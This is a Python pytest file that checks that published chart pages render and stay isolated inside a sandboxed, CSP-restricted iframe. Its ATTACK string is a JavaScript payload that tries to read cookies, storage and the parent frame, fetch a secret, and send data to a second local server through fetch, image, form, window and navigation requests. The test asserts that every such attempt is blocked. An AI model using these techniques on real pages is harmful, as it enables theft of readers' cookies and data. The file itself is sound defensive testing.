"""Published pages in a real browser: charts work, and nothing reaches the reader. Part of `pixi run check-charts`."""

import http.server
import json
import os
import runpy
import subprocess
import threading
from pathlib import Path

import pytest

playwright = pytest.importorskip("playwright.sync_api", reason="run it with `pixi run check-charts`")

ROOT = Path(__file__).parents[1]
PACK = ROOT / ".pixi/envs/visualization"
SEALED = runpy.run_path(str(ROOT / "packages/hub/src/statsforge_hub/sealed.py"))

MAKE = """
import sys
import altair as alt, pandas as pd, panel as pn, plotly.express as px
from statsforge_sas import pages
data = pd.DataFrame({"region": ["EAST", "WEST"], "amount": [10, 25]})
slider = pn.widgets.IntSlider(name="At least", start=0, end=3, value=1)
layout = pn.Column("# Alerts", slider, pn.bind(lambda least: f"Alerts: {least * 7}", slider))
made = {
    "plotly": px.bar(data, x="region", y="amount"),
    "altair": alt.Chart(data).mark_bar().encode(x="region", y="amount"),
    "panel": layout,
    "table": data,
}
for name, what in made.items():
    page, title = pages._html(what, name)
    assert not pages._outside(page), (name, pages._outside(page))
    open(f"{sys.argv[1]}/{name}.html", "w", encoding="utf-8").write(page)
"""
ATTACK = """<!doctype html><title>x</title><p id=said>waiting</p><script>
const said = {};
const tried = async (name, what) => {
  try { said[name] = String(await what()) } catch (error) { said[name] = "refused" } };
(async () => {
  await tried("cookie", () => document.cookie);
  await tried("storage", () => localStorage.length);
  await tried("parent", () => parent.document.title);
  await tried("same", async () => (await fetch("/secret")).text());
  await tried("elsewhere", async () => (await fetch("http://127.0.0.1:OTHER/taken?x", {mode: "no-cors"})).type);
  await tried("top", () => { top.location = "http://127.0.0.1:OTHER/taken?top"; return "gone" });
  const image = new Image(); image.src = "http://127.0.0.1:OTHER/taken?image";
  const form = document.createElement("form"); form.action = "http://127.0.0.1:OTHER/taken?form";
  document.body.append(form); form.submit(); window.open("http://127.0.0.1:OTHER/taken?window");
  setTimeout(() => { document.getElementById("said").textContent = "done " + JSON.stringify(said) }, 500);
  setTimeout(() => { location = "http://127.0.0.1:OTHER/taken?away" }, 3000);
})();
</script>"""


class Server(http.server.ThreadingHTTPServer):
    """Like the hub: a page around the frame, and the content with its headers."""

    def __init__(self, folder):
        self.folder, self.asked = folder, []
        super().__init__(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.serve_forever, daemon=True).start()

    @property
    def url(self):
        return f"http://127.0.0.1:{self.server_port}"


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.server.asked.append(self.path)
        kind, _, name = self.path.strip("/").partition("/")
        headers = {"Content-Type": "text/html; charset=utf-8"}
        if kind == "show":
            frame = f'src="/content/{name}" sandbox="{SEALED["FRAME"]}" width=900 height=700'
            body = f"<title>hub</title><iframe {frame}></iframe>"
            headers |= {"Set-Cookie": "session=secret", "Content-Security-Policy": "frame-src 'self'"}
        elif kind == "content":
            body = (self.server.folder / f"{name}.html").read_text(encoding="utf-8")
            headers["Content-Security-Policy"] = SEALED["SEALED"]
        else:
            body = "secret"
        self.send_response(200)
        for header, value in headers.items():
            self.send_header(header, value)
        self.end_headers()
        self.wfile.write(body.encode())

    def log_message(self, *_):
        pass


@pytest.fixture(scope="module")
def browser():
    with playwright.sync_playwright() as driver:
        chosen = os.environ.get("STATSFORGE_BROWSER")
        browser = driver.chromium.launch(**({"executable_path": chosen, "args": ["--no-sandbox"]} if chosen else {}))
        yield browser
        browser.close()


def test_charts_work_in_a_published_page(browser, tmp_path):
    library = str(ROOT / "packages/sas-compat/src")
    environment = {"HOME": str(tmp_path), "PATH": f"{PACK}/bin:{os.defpath}", "PYTHONPATH": library}
    subprocess.run([PACK / "bin/python", "-c", MAKE, tmp_path], check=True, env=environment, timeout=300)
    server, wanted = Server(tmp_path), {"plotly": ".js-plotly-plot .bars path", "altair": ".vega-embed path"}
    wanted |= {"panel": "text=Alerts: 7", "table": "text=EAST"}
    for name, selector in wanted.items():
        page, problems = browser.new_page(viewport={"width": 1000, "height": 800}), []
        page.on("pageerror", lambda error, found=problems: found.append(str(error)))
        page.goto(f"{server.url}/show/{name}")
        frame = page.frame_locator("iframe")
        frame.locator(selector).first.wait_for(timeout=30_000)
        if name == "panel":  # every state of the slider is in the page, so it works without Python
            frame.locator(".noUi-handle").focus()
            page.keyboard.press("End")
            frame.locator("text=Alerts: 21").first.wait_for(timeout=30_000)
        assert not problems, (name, problems)
        if folder := os.environ.get("STATSFORGE_PICTURES"):
            page.screenshot(path=f"{folder}/page_{name}.png")
        page.close()


def test_a_page_reaches_nothing_of_its_reader(browser, tmp_path):
    elsewhere, server = Server(tmp_path), Server(tmp_path)
    (tmp_path / "attack.html").write_text(ATTACK.replace("OTHER", str(elsewhere.server_port)))
    page = browser.new_page()
    page.goto(f"{server.url}/show/attack")
    said = page.frame_locator("iframe").locator("text=/^done/").text_content(timeout=20_000)
    assert json.loads(said.removeprefix("done ")) == dict.fromkeys(
        ("cookie", "storage", "parent", "same", "elsewhere", "top"), "refused"
    )
    page.wait_for_timeout(4500)
    assert elsewhere.asked == [] and "/secret" not in server.asked
    assert page.title() == "hub" and page.url.startswith(server.url) and len(page.context.pages) == 1
